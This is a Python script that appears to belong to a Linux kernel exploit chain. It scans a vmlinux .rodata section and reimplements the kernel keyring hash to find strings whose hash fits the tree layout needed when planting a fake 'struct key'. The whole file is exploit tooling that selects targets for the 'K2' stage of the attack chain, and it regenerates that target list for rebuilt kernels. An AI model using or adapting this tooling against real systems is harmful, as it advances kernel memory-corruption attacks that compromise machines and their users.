#!/usr/bin/env python3
"""Scan a vmlinux .rodata section for descriptions usable as K2 static targets.

The full chain plants a fake `struct key` whose description pointer points at
a readable kernel .rodata string.  The string's hash must satisfy the tree
geometry the chain expects:

  hash bit 0 == 1
  shortcut slot (hash >> 4) & 0xf in [5, 15]
  payload node slot (hash >> 8) & 0xf == 5

This reproduces the selection performed by k2_select_target() so the list can
be regenerated for a rebuilt kernel.

Usage:
  scan_targets.py --vmlinux vmlinux --text 0xffffffff81000000 \
      --type 0xffffffff846f8de0 --domain 0xffffffff846f8590 [--min-len 200]
"""
import argparse
import struct
import subprocess
import sys

MASK64 = (1 << 64) - 1


def mult_64x32_and_fold(x, y):
    x &= MASK64
    y &= 0xFFFFFFFF
    hi = ((x >> 32) & 0xFFFFFFFF) * y
    lo = (x & 0xFFFFFFFF) * y
    return (lo + ((hi & 0xFFFFFFFF) << 32) + (hi >> 32)) & MASK64


def key_hash(key_type, domain, data, keyring=False):
    acc = mult_64x32_and_fold(key_type, (len(data) + 13) & 0xFFFFFFFF)
    acc = mult_64x32_and_fold(acc, 9207)
    acc = mult_64x32_and_fold(acc, domain & 0xFFFFFFFF)
    acc = mult_64x32_and_fold(acc, 9207)
    for off in range(0, len(data), 4):
        piece = int.from_bytes(data[off:off + 4].ljust(4, b"\0"), "little")
        acc = mult_64x32_and_fold(acc, piece)
        acc = mult_64x32_and_fold(acc, 9207)
    if not keyring and (acc & 0xF) == 0:
        acc |= (acc >> 60) | 1
    elif keyring and (acc & 0xF) != 0:
        acc = (acc + (acc << 4)) & ~0xF
    return acc & MASK64


def read_section(path, name):
    import re
    out = subprocess.check_output(["readelf", "-SW", path], text=True)
    pat = re.compile(
        r"^\s*\[\s*\d+\]\s+(\S+)\s+\S+\s+([0-9a-fA-F]+)\s+([0-9a-fA-F]+)"
        r"\s+([0-9a-fA-F]+)\s")
    for line in out.splitlines():
        m = pat.match(line)
        if not m or m.group(1) != name:
            continue
        addr, off, size = (int(m.group(2), 16), int(m.group(3), 16),
                           int(m.group(4), 16))
        with open(path, "rb") as f:
            f.seek(off)
            return addr, f.read(size)
    raise SystemExit(f"section {name} not found")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--vmlinux", required=True)
    ap.add_argument("--text", type=lambda x: int(x, 0),
                    default=0xFFFFFFFF81000000)
    ap.add_argument("--type", type=lambda x: int(x, 0), required=True)
    ap.add_argument("--domain", type=lambda x: int(x, 0), required=True)
    ap.add_argument("--min-len", type=int, default=200)
    ap.add_argument("--limit", type=int, default=20)
    args = ap.parse_args()

    addr, data = read_section(args.vmlinux, ".rodata")
    print(f".rodata vaddr={addr:#x} size={len(data):#x}")

    candidates = []
    i = 0
    n = len(data)
    while i < n:
        # NUL-terminated, printable ASCII run
        j = i
        while j < n and data[j] != 0:
            j += 1
        if j == n:
            break
        s = data[i:j]
        if len(s) >= args.min_len and all(0x20 <= c < 0x7F for c in s):
            h = key_hash(args.type, args.domain, s)
            if (h & 1 and 5 <= ((h >> 4) & 0xF) < 16 and
                    ((h >> 8) & 0xF) == 5):
                candidates.append((addr + i, len(s), h, s[:48]))
        i = j + 1

    print(f"candidates={len(candidates)}")
    for va, ln, h, head in candidates[:args.limit]:
        print(f"  {va:#018x} len={ln} hash={h:#018x} {head!r}")


if __name__ == "__main__":
    main()
